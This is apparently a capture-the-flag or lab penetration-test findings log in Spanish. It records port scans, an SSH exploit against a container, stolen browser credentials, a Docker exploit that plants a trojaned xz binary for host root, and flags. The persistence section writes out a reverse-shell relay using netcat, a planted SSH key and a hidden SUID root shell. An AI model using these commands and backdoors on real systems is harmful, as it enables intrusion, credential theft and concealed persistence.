# FINDINGS

| # | fase | hallazgo | comando | artefacto | ts |
| --- | --- | --- | --- | --- | --- |
| 1 | F1 | 22/tcp ssh, 80/tcp http | nmap -p- -Pn | loot/nmap-all.nmap | 2026-11-28 02:13 |
| 2 | F1 | OpenSSH 10.6, nginx 1.24.0 Ubuntu, Basic realm Zentara | nmap -sCV | loot/nmap-svc.nmap | 2026-11-28 02:14 |
| 3 | F2 | 404 Flask sin auth, rutas reales 401 | curl | logs/2026-11-27.log | 02:14 |
| 4 | F4 | CVE-2026-123158: alpine abre por 2do intento (password 300xA) | notes/sshole_paramiko.py | log 02:16 | 02:16 |
| 5 | F4 | contenedor Docker Alpine, ~ | — | log 02:16 | 02:16 |
| 6 | F4 | logins.json base64: bob:<redacted> | cat logins.json | loot/key4.db, loot/creds.txt | 02:16 |
| 7 | F5 | SSH bob uid=1001, user flag <redacted-hex32> | sshpass | loot/user.txt | 02:18 |
| 8 | F5 | web 200 con bob; /docs: /deploy → PUT /containers/<c>/archive | curl | loot/web/docs.html | 02:18 |
| 9 | F5 | Docker 29.5.0 (<29.5.1) → CVE-2026-41567 | curl /status | loot/web/status.html | 02:19 |
| 10 | F5 | plant xz estático + trigger tar.xz → ejecución root host | gcc -static, curl -F | notes/*.tar* | 02:21 |
| 11 | F5 | root host: uid=0, root.txt <redacted-hex32> | bash socket | log L562-569 | 02:39 |
| 12 | F5 | shell root interactivo y persistencia (clave bob, SUID) | tmux send-keys | loot/id_dt, loot/root.txt | 02:39 |

## Cadena
F-001 → F-002/F-003 (servicios) → F-004 (rutas auth) → F-006 (SSHole alpine) → F-007 (creds firefox) → F-008 (bob, user flag) → F-009/F-010 (deploy + docker 29.5.0) → F-011 (xz troyano) → F-014 (canal túnel) → F-012 (root host + root flag).

## Persistencia (para reentrada)
- Trigger: `curl -u bob:<redacted> -F 'archive=@notes/trigger.tar.xz' -F 'workspace=/workspace' http://<target-ip>/deploy` con túnel `ssh -R 4445` + relay `busybox nc -lk -p 4446 -e busybox nc 127.0.0.1 4445` y listener local 4444.
- Clave `loot/id_dt` en ~/.ssh (contenedor) y /root/.ssh/authorized_keys (host).
- SUID `/tmp/.rootshell` en host (host; no ejecutable desde el contenedor).
